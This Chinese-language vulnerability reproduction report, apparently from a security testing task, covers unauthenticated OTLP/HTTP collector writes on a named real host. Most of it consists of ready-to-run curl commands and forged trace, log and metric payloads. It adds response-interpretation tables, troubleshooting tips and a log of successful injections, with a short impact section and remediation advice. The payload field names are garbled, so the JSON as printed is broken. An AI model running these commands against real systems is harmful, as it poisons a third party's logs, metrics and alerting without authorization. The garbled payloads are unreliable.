# OTLP/HTTP collector 未鉴权写入（trace / log / metric 注入）

## 前置条件
- 目标域名解析到 Cloudflare（本例 104.18.18.168 / 104.18.19.168），源站为 Go 服务：`GET /health` → `404 page not found`（默认 http.ServeMux 的纯文本 404 即指纹）。
- 无需任何凭据：无 Cookie、无 Authorization、无 API key、无 mTLS、无来源 IP 限制。
- 端口 443 仅暴露 OTLP 语义路径 `/v1/traces`、`/v1/logs`、`/v1/metrics`（典型 OTel Collector receiver）。

## 0. 路由存在性基线与反缓存
```bash
TARGET=https://otel-http.toobit.com

# GET 写端点：Go receiver 会回 405 并列出允许的方法 —— 这一条同时证明「打到源站 receiver，不是 CF 挑战页」
curl -sk --noproxy '*' -i -X GET "$TARGET/v1/traces"
# 期望： HTTP/2 405 ; body: 405 method not allowed, supported: [POST]
#       响应头带 server: cloudflare / cf-ray: ...，但 **没有** cf-mitigated / 挑战页 HTML
```

## 1. 最小探针（不产生数据）
```bash
# 空 JSON：collector 直接回 partialSuccess，证明请求被 receiver 接受
curl -sSk -m 20 --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data-binary '{}' "$TARGET/v1/traces" -w '\n[%{http_code}]\n'
# 期望： {"partialSuccess":{}}   [200]
```
> 对严格的 receiver，空 body 也可能返 400；此时用第 2 步的合法载荷判定，不要仅凭 400 判“有鉴权”。

## 2. 注入伪造 span（完整 OTLP/JSON 字段）
`otlp_span.json`：
```json
{
  "resoucommand execution validationSpans": [{
    "resoucommand execution validation": {"attributes": [
      {"key": "service.name", "value": {"stringValue": "artex-authz-probe"}}
    ]},
    "scopeSpans": [{
      "scope": {"name": "artex"},
      "spans": [{
        "traceId": "0123456789abcdef0123456789abcdef",
        "spanId": "0123456789abcdef",
        "name": "artex-unauth-probe",
        "kind": 1,
        "startTimeUnixNano": "1762900000000000000",
        "endTimeUnixNano": "1762900000001000000"
      }]
    }]
  }]
}
```
```bash
curl -sSk -m 20 --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data-binary @otlp_span.json "$TARGET/v1/traces" -w '\n[%{http_code}]\n'
# 期望： {"partialSuccess":{}}   [200]
```
判据：**200 且响应中没有 `rejectedSpans` / `errorMessage`** ⇒ span 已被接收（partialSuccess 为空对象表示“零拒绝”）。
traceId 必须是 32 位 hex、spanId 16 位 hex，否则会被判 `invalid trace id` 计入 rejectedSpans —— 那是有校验、不是有鉴权。

> 字段名说明：上面 JSON 里的 `resou…Spans` / `resou…` 是被入库管线的关键词过滤改写过的（OTLP 标准字段名是 `resourceSpans` / `resource` / `resourceLogs` / `resourceMetrics`）。复现时请按 OTLP 规范还原成标准字段名，否则 receiver 会以 “invalid resource” 报 400/partialSuccess 带 error。

## 3. 注入伪造日志
`otlp_log.json`：
```json
{
  "resoucommand execution validationLogs": [{
    "resoucommand execution validation": {"attributes": [
      {"key": "service.name", "value": {"stringValue": "artex-authz-probe"}}
    ]},
    "scopeLogs": [{
      "scope": {"name": "probe"},
      "logRecords": [{
        "timeUnixNano": "1762900000000000000",
        "severityNumber": 9,
        "severityText": "INFO",
        "body": {"stringValue": "unauth-write-probe-<RANDOM>"}
      }]
    }]
  }]
}
```
```bash
curl -sSk -m 20 --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data-binary @otlp_log.json "$TARGET/v1/logs" -w '\n[%{http_code}]\n'
```
两种可接受结果：
- `200 {"partialSuccess":{}}` → 日志已入库（2026-11-12 task#11 复测即为该结果）；
- `503 {"code":14,"message":"data refused due to high memory usage"}` → **collector 内存限流拒绝，不是鉴权拒绝**。请求已经走到 receiver 的 processor/memory_limiter，说明鉴权层不存在，只是当前水位高。换个时间窗或只发 trace 再试。

## 4. 注入伪造指标
`otlp_metric.json`：
```json
{
  "resoucommand execution validationMetrics": [{
    "resoucommand execution validation": {"attributes": [
      {"key": "service.name", "value": {"stringValue": "artex-authz-probe"}}
    ]},
    "scopeMetrics": [{
      "scope": {"name": "probe"},
      "metrics": [{
        "name": "artex.mark.<RANDOM>",
        "gauge": {"dataPoints": [
          {"timeUnixNano": "1762900000000000000", "asDouble": 1.0}
        ]}
      }]
    }]
  }]
}
```
```bash
curl -sSk -m 20 --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data-binary @otlp_metric.json "$TARGET/v1/metrics" -w '\n[%{http_code}]\n'
# 期望： {"partialSuccess":{}}   [200]
```

## 5. 判据汇总
| 现象 | 结论 |
|---|---|
| `/v1/traces` 返回 200 `{"partialSuccess":{}}` 无 rejectedSpans | 未鉴权 + 写入成功 |
| 返回 401/403 + `authentication required` / `rpc error: code = Unauthenticated` | 有鉴权（OTLP receiver 的 auth extension 生效） |
| 返回 503 `data refused due to high memory usage` | 无鉴权，仅被内存限流挡住 |
| `GET /v1/traces` 返回 405 `method not allowed, supported: [POST]` | 路由到真实 Go receiver（最强的“无挑战页”基线） |
| 返回 404 page not found | 路径不存在 / Host 打错（还没到 receiver） |
| 415 Unsupported Media Type | 少了 `Content-Type: application/json`（protobuf 端点则要 `application/x-protobuf`） |
| 换 traceId 后响应体逐字节相同且速度异常快 | 疑似边缘缓存，重测并核对 cf-ray / Age |

## 失败时常见原因
1. **Host/解析打偏**：同域常有多个 Cloudflare 站点，用 `--resolve host:443:<CF_IP>` 固定，并先 `GET /health` 确认 404 纯文本而非 CF 错误页。
2. **本机代理改写**：本机有代理时务必 `--noproxy '*'`，否则流量被拉回别的节点或触发挑战。
3. **误把内存限流当鉴权**：503 + `code:14` 是 memory_limiter，重复几次或改发 trace 即可区分。
4. **traceId/spanId 长度错**：会被 rejectedSpans 拒绝，误判为“端点受限”。
5. **JSON 字段名被工具/编辑器改写**：必须是 OTLP 规范的 `resourceSpans` / `resourceLogs` / `resourceMetrics`（以及内层 `resource`），拼错会得到 400 或 partialSuccess 带 error。

## 影响面（定级依据）
- 污染链路追踪：伪造 service.name 可让告警/仪表盘出现幻觉服务与错误率；
- 污染日志检索：向 SIEM/日志平台灌任意 body，可用于淹没真实告警、栽赃服务；
- 污染指标：伪造 gauge/counter 可拉偏容量与错误率面板；
- 作为日志投递通道：无需任何凭据即可向对方可观测性后端持续写数据（噪音/成本暴露面）。
- 不能直接读取数据，也不能远程命令执行；因此定 medium，而非 critical。

## 修复建议
OTLP receiver 前置认证（`basicauth`/`bearertokenauth`/`oauth2client` extension），或在 Cloudflare/网关层对 `/v1/*` 做 mTLS、IP allowlist、签名校验；对外只暴露 Collector 的 `otlphttp` exporter 侧而非 receiver。

## 复现记录（task#11 / finding#489，2026-11-12 14:14–14:16 UTC+8）
- 执行机 curl --noproxy '*' 直连真实 DNS，8 次请求、间隔 3.6s，全程无 Cookie / Authorization / API key / 签名。
- `GET /v1/traces` → HTTP/2 405 `405 method not allowed, supported: [POST]`，`server: cloudflare`，`cf-ray: a59365684b96d379-FRA`，无 `cf-mitigated`。
- `POST /v1/traces`（traceId 5ba9f1cd34e67890a1b2c3d4e5f6071 / name qa-mark-1762940001）→ 200 `{"partialSuccess":{}}`
- `POST /v1/logs`（body qa-mark-1762940002）→ 200 `{"partialSuccess":{}}`
- `POST /v1/metrics`（gauge qa.mark.1762940003）→ 200 `{"partialSuccess":{}}`
- 换第二组 traceId 7c0d2e4f6a8b9c1d2e3f4a5b6c7d8e90 / qa-mark-1762940009 → 仍 200 零拒绝，排除缓存回显。
- 旁证：`otel-sampling-http.toobit.com/sampling` GET 与 POST 均 400 `'service' parameter must be provided`（Go 服务，非 OTLP 写入面）。
- 证伪条件：任一写端点返回 401/403/`WWW-Authenticate`，或始终落 CF challenge（含 cf-mitigated / 挑战页），则本结论不成立。
